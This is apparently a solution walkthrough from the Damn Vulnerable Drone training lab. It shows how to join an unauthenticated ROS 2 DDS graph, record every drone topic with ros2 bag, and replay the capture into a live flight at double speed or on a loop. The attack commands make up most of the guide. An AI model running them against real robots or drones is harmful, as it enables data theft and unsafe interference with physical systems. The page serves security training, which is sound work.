# ROS 2 Topic Replay

**Category:** Exfiltration

**Tagline:** *Record the live ROS 2 graph with ros2 bag, then replay the captures offline or back into the live graph for a confused-state attack.*

**Source:** [Damn Vulnerable Drone Wiki](https://github.com/nicholasaleks/Damn-Vulnerable-Drone/wiki/ROS-2-Topic-Replay)

---

## Description

`ros2 bag` is the standard ROS 2 logging tool — it records selected (or all) topics to a SQLite or MCAP bag file, and can replay them later either against an isolated graph or against the same graph they were recorded from.

In an unauthenticated graph, anyone on the domain can run `ros2 bag record -a`. The bag captures:

- Every sensor topic (camera frames, GPS fix, IMU, etc.)
- Every command topic
- Every state/telemetry topic

This walkthrough demonstrates both halves of the attack:

1. **Exfiltration**: record a full flight's worth of telemetry and sensor data with no special privilege.
2. **Confused-state**: replay the bag back into the live graph during a later flight. Subscribers that don't deduplicate by timestamp or sequence will see two streams interleaved — yesterday's flight and today's — and may produce undefined behavior.

---

## Resources

- [ros2 bag documentation](https://docs.ros.org/en/humble/Tutorials/Beginner-CLI-Tools/Recording-And-Playing-Back-Data/Recording-And-Playing-Back-Data.html)
- [MCAP file format](https://mcap.dev/)

---

## Solution Guide

### Step 1. Stand Up an Attacker Container

The `-v` bind mount lets you carry the bag file back to the host afterwards:

```bash
docker pull osrf/ros:humble-desktop
docker run -it --network=simulator --ip=10.13.0.10 \
    -v /tmp/dvd-bags:/bags \
    --name ros_humble_bagger osrf/ros:humble-desktop bash
```

### Step 2. Join the Lab's DDS Graph

```bash
apt-get update && apt-get install -y ros-humble-rmw-cyclonedds-cpp

cat > /etc/cyclonedds.xml <<'EOF'
<?xml version="1.0" encoding="UTF-8"?>
<CycloneDDS xmlns="https://cdds.io/config">
  <Domain id="any">
    <General>
      <AllowMulticast>false</AllowMulticast>
    </General>
    <Discovery>
      <Peers>
        <Peer address="10.13.0.3"/>
        <Peer address="10.13.0.5"/>
      </Peers>
    </Discovery>
  </Domain>
</CycloneDDS>
EOF

export ROS_DOMAIN_ID=42
export RMW_IMPLEMENTATION=rmw_cyclonedds_cpp
export CYCLONEDDS_URI=file:///etc/cyclonedds.xml
source /opt/ros/humble/setup.bash
```

### Step 3. Record All Topics (Exfiltration Phase)

```bash
cd /bags
ros2 bag record -a -o drone_flight_001

# Or record specific high-value topics
ros2 bag record \
    /mavlink/from \
    /webcam/image_raw \
    /tf \
    /diagnostics \
    -o drone_sensitive_data
```

Let this run during an active flight. Then stop with `Ctrl+C`.

### Step 4. Inspect the Bag

```bash
ros2 bag info drone_flight_001/

# List all topics in bag
ros2 bag info drone_flight_001/ | grep "Topic:"
```

### Step 5. Replay Attack (Confused-State Phase)

During a subsequent flight, replay the recorded bag back into the live graph:

```bash
# Replay at 2x speed to overwhelm sensors
ros2 bag play drone_flight_001/ --rate 2.0

# Loop replay continuously
ros2 bag play drone_flight_001/ --loop
```

### Expected Impact

- Subscribers receive interleaved data: live sensor data mixed with replayed historical data
- Systems that don't validate message timestamps may compute incorrect state estimates
- Camera subscribers will render replayed frames between live frames — visual disruption
